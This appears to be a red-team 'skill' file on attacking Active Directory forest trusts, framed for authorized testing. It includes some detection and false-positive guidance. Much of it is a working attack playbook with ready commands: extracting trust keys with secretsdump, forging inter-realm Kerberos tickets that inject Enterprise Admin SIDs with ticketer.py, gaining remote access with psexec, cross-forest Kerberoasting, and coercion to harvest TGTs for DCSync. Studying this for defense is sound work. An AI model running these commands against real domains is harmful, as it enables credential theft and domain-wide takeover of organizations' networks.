---
name: performing-active-directory-forest-trust-attack
description: Enumerate and audit Active Directory forest trust relationships using
  Impacket for SID filtering analysis, trust key extraction, cross-forest SID history
  abuse detection, and inter-realm Kerberos ticket assessment. Use when red-teaming
  multi-forest AD environments or auditing forest trusts for cross-forest privilege
  escalation and trust ticket forgery exposure.
domain: cybersecurity
subdomain: red-team
tags:
- active-directory
- forest-trust
- impacket
- SID-filtering
- kerberos
- red-team
- trust-enumeration
version: '1.0'
author: mahipal
license: Apache-2.0
nist_csf:
- ID.RA-01
- GV.OV-02
- DE.AE-07
mitre_attack:
- T1595
- T1190
- T1059
- T1078
- T1558.003
---

# Performing Active Directory Forest Trust Attack

## Overview

Active Directory forest trusts enable authentication across organizational boundaries but introduce attack surface if misconfigured. This skill uses impacket to enumerate trust relationships, analyze SID filtering configuration, detect SID history abuse vectors, perform cross-forest SID lookups via LSA/LSAT RPC calls, and assess inter-realm Kerberos ticket configurations for trust ticket forgery risks.


## When to Use

- When conducting security assessments that involve performing active directory forest trust attack
- When following incident response procedures for related security events
- When performing scheduled security testing or auditing activities
- When validating security controls through hands-on testing

## Prerequisites

- Python 3.9+ with `impacket`, `ldap3`
- Domain credentials with read access to AD trust objects
- Network access to Domain Controllers (ports 389, 445, 88)
- Authorized penetration testing engagement or lab environment


> **Legal Notice:** This skill is for authorized security testing and educational purposes only. Unauthorized use against systems you do not own or have written permission to test is illegal and may violate computer fraud laws.

## Steps

1. Enumerate forest trust relationships via LDAP trusted domain objects
2. Query trust attributes and SID filtering status for each trust
3. Perform SID lookups across trust boundaries using LsarLookupNames3
4. Enumerate foreign security principals in trusted domains
5. Check for SID history on cross-forest accounts
6. Assess trust direction and transitivity for lateral movement paths
7. Generate trust security audit report with risk findings

## Expected Output

- JSON report listing all trust relationships, SID filtering status, foreign principals, trust direction/transitivity, and risk assessment
- Cross-forest attack path analysis with remediation recommendations


## Skill Improvement Loop — Attack & Detection Addendum

### Prerequisites
- Tooling: Python 3.9+ with impacket (secretsdump, ticketer, findDelegation), ldap3, ldapsearch/ldp.exe; optional Rubeus, Mimikatz, BloodHound/SharpHound, PowerView, DSInternals.
- Access: Domain credentials with read access to AD trust objects (TDOs); DA/Enterprise Admin only for trust-key extraction (DCSync/LSA). Authorized lab/engagement.
- Network: DCs reachable on 389 (LDAP), 445 (SMB), 88 (Kerberos), 135 (RPC/LSA), 3268 (GC).
- Knowledge: Forest vs domain security boundary, SID filtering semantics, trust attributes bitmask, inter-realm Kerberos (krbtgt/PARTNER referral TGT), PAC ExtraSids/SIDHistory.
- Lab safety: Snapshot DCs; trust changes are forest-wide. Reset trust passwords after testing (`netdom trust ... /resetpw`).

### Signals (where to look)
- trustAttributes bitmask: 0x00000001 NON_TRANSITIVE; 0x00000004 QUARANTINED_DOMAIN (SID filtering full / TGT delegation off); 0x00000008 FOREST_TRANSITIVE; 0x00000020 WITHIN_FOREST; 0x00000040 TREAT_AS_EXTERNAL (relaxes forest SID filtering -> RID<1000 only); 0x00000080 USES_RC4_ENCRYPTION; 0x00000100 CROSS_ORGANIZATION (selective auth); 0x00000200 CROSS_ORGANIZATION_NO_TGT_DELEGATION; 0x00000400 PIM_TRUST (with TREAT_AS_EXTERNAL); 0x00000800 CROSS_ORGANIZATION_ENABLE_TGT_DELEGATION.
- SIDFilteringQuarantined (external trusts) / SIDFilteringForestAware (forest trusts) = False -> SID history injection possible.
- TGTDelegation = True (unconstrained-delegation TGT forwarding across trust).
- TrustDirection: 1=inbound, 2=outbound, 3=bidirectional.
- Foreign security principals (FSPs) in groups; empty groups nested into Backup Operators/Account Operators.
- Trust accounts ending in $ (inter-realm) with weak/RC4 keys.
- Orphaned trusts (partner domain gone but TDO remains).

### Techniques
1. Trust enumeration (LDAP): `ldapsearch -b "CN=System,DC=..." "(objectClass=trustedDomain)" cn trustDirection trustType trustAttributes`; PowerView Get-DomainTrust; BloodHound trust edges.
2. SID filtering analysis: parse TDO attributes; classify quarantine/forest-aware/TREAT_AS_EXTERNAL. If relaxed -> SID spoofing with RID>=1000.
3. Trust key extraction (requires DA on a DC): `secretsdump.py ... -just-dc-user 'PARTNER$'` (NTLM of inter-realm account) or new `-trust-keys` (DRSUAPI) which derives AES256/AES128/RC4 inter-realm keys with correct (partner FQDN) salt; Mimikatz `lsadump::trust /patch`.
4. Inter-realm TGT forgery (ExtraSids): `ticketer.py -nthash <trust-key> -domain-sid <compromised_sid> -domain <compromised_fqdn> -extra-sid <target_sid>-519 -spn krbtgt/<target_fqdn> user`; then `psexec ... -k`.
   - Cross-forest: inject EA SID (-519) or DA (-512) if filtering relaxed; otherwise target well-known SIDs (Authenticated Users S-1-5-11, Everyone) or high-RID custom groups.
5. Same-forest ExtraSID (child->root EA): golden ticket with child krbtgt + parent EA SID in SIDHistory; works because intra-forest SID filtering disabled.
6. TGT delegation abuse: if ENABLE_TGT_DELEGATION set, coerce auth (SpoolSample/DFSCoerce/PetitPotam) from trusted side to a resource with unconstrained delegation in trusting forest; harvest forwarded TGT -> DCSync.
7. Cross-forest Kerberoasting: `GetUserSPNs.py -target-domain <trusted> ... -request`; RC4 (0x17) preferred; monitor cross-realm TGS.
8. PAM trust / shadow principals: bastion forest compromise -> abuse shadow memberships in production groups; treat bastion as Tier 0.
9. Shared secrets / service account reuse: dump `_SC_` plaintexts from Forest A; test in Forest B.
10. Orphaned trust abuse: no SID filtering on orphaned trust -> forge EA SID via trust key.
11. Selective auth bypass: if CROSS_ORGANIZATION set, only Allowed-to-Authenticate; abuse accounts granted that right.

### Validation bar
- Confirm trust exists and direction/transitivity via LDAP + `nltest /domain_trusts`.
- Verify filtering state with `Get-ADTrust -Filter * | Select Name, SIDFilteringQuarantined, SIDFilteringForestAware, TGTDelegation`.
- Test forged ticket: `klist` shows inter-realm referral; access target resource (`psexec`/`wmiexec`) succeeds with injected SID.
- Cross-check PAC ExtraSids against issuing DC's domain; SIDHistory contains external -512/-519.
- Confirm key correctness: AES salt uses partner FQDN (not NetBIOS) — test decryption of referral TGT.
- BloodHound trust edges show exploitable path; re-run after remediation to confirm closure.
- Detection validation: 4768/4769 with cross-realm + RC4 + anomalous SIDHistory; 4716 trust modifications; 4675 filtered SIDs.

### False-positive rules
- Legitimate cross-forest migration with SID History enabled (planned migrations) -> not an attack; verify change tickets.
- TREAT_AS_EXTERNAL legitimately set for migrations/PIM trusts (0x400) -> expected; confirm documented business need.
- Cross-realm TGS for shared resources/services are normal; baseline service accounts.
- RC4 usage may be legacy-required; not alone malicious.
- Selective auth (CROSS_ORGANIZATION) reduces exposure; don't flag as vulnerability.
- Intra-forest trusts have SID filtering disabled by design — not a finding.
- 4768 from DC accounts during replication are benign.

### Edge cases / bypasses
- Server 2025+ RID hardening: golden ticket RID must be >=1000 or use well-known SIDs; default AD principals (RID<1000) filtered.
- One-way trusts: only outbound direction usable; trust key may only exist one way (secretsdump handles one-way).
- Forest trust with selective authentication: need Allowed-to-Authenticate on target computers.
- MIT/Kerberos realm trusts: no SID filtering semantics same as AD; different key types.
- AAD (cloud) trusts: different attack surface (Pass-through auth, Seamless SSO).
- Orphaned trusts: partner gone but TDO persists -> no filtering; high risk.
- Trust password rotation: keys change; old forged tickets invalidate after rotation.
- AES vs RC4: if RC4 disabled (CVE-2022-37966), must use AES keys with correct salt.
- PIM trusts (0x400) require treat-as-external; verify both bits.

### Examples with code
- Enumerate: `ldapsearch -x -H ldap://dc01.corp.local -b "CN=System,DC=corp,DC=local" "(objectClass=trustedDomain)" cn trustDirection trustType trustAttributes`
- Check filtering: `Get-ADTrust -Filter * | Select Name,Direction,SIDFilteringQuarantined,SIDFilteringForestAware,TGTDelegation`
- Trust keys: `secretsdump.py 'corp.local/admin:Pass@dc01' -trust-keys` (or `-just-dc-user 'PARTNER$'`)
- Forge: `ticketer.py -nthash <trustkey> -domain-sid S-1-5-21-child -domain child.corp.local -extra-sid S-1-5-21-parent-519 -spn krbtgt/corp.local Administrator`
- Access: `export KRB5CCNAME=Administrator.ccache; psexec.py corp.local/Administrator@parent-dc -k -no-pass`
- Cross-forest Kerberoast: `GetUserSPNs.py 'child.corp.local/user:pass' -target-domain corp.local -dc-ip <dc> -request`
- TGT delegation check: `Get-ADTrust -Filter * | Where {$_.TrustAttributes -band 0x800}`

### Sources
- The Hacker Recipes — Trusts: https://www.thehacker.recipes/ad/movement/trusts/
- SpecterOps — New AD Trusts Attack Paths in BloodHound (2025): https://specterops.io/blog/2025/06/25/good-fences-make-good-neighbors-new-ad-trusts-attack-paths-in-bloodhound/
- Dirkjan Mollema — AD forest trusts part 2 (transitivity): https://dirkjanm.io/active-directory-forest-trusts-part-two-trust-transitivity/
- Hackers Manifest — AD Trust Attacks: https://hackersmanifest.com/internal-pentest/05m-trust-attacks/
- Agensi — Cross-Forest Trust Abuse: https://www.agensi.io/skills/cross-forest-trust-abuse
- nhimg.org — AD Trusts & SID Filtering Guide: https://nhimg.org/active-directory-trusts-sid-filtering-guide
- Guerrilla ADTRUST checks: https://guerrilla.army/docs/checks/adtrust-008
- Fortra/impacket commit — secretsdump trust keys (#2207): https://github.com/fortra/impacket/commit/5377e9d23cc5edcfba11c75b7c07c1a89c924c1f
- Capture0x ActiveDirectory-SAST trust_attacks.yml: https://github.com/capture0x/ActiveDirectory-SAST/blob/main/trust_attacks.yml
- harmj0y — Not a Security Boundary: Breaking Forest Trusts: https://blog.harmj0y.net/redteaming/not-a-security-boundary-breaking-forest-trusts/
- adsecurity.org — https://adsecurity.org/?p=1640, https://adsecurity.org/?p=4056
- MS-ADTS / MS-PAC (SID filtering spec): https://docs.microsoft.com/en-us/openspecs/windows_protocols/ms-pac/55fc19f2-55ba-4251-8a6a-103dd7c66280


```bash
# Enumerate trusts
ldapsearch -x -H ldap://dc01.corp.local -b "CN=System,DC=corp,DC=local" "(objectClass=trustedDomain)" cn trustDirection trustType trustAttributes
# Check filtering
Get-ADTrust -Filter * | Select Name,Direction,SIDFilteringQuarantined,SIDFilteringForestAware,TGTDelegation
# Extract trust keys
secretsdump.py 'corp.local/admin:Pass@dc01' -trust-keys
# Forge inter-realm TGT
ticketer.py -nthash <trustkey> -domain-sid S-1-5-21-child -domain child.corp.local -extra-sid S-1-5-21-parent-519 -spn krbtgt/corp.local Administrator
```

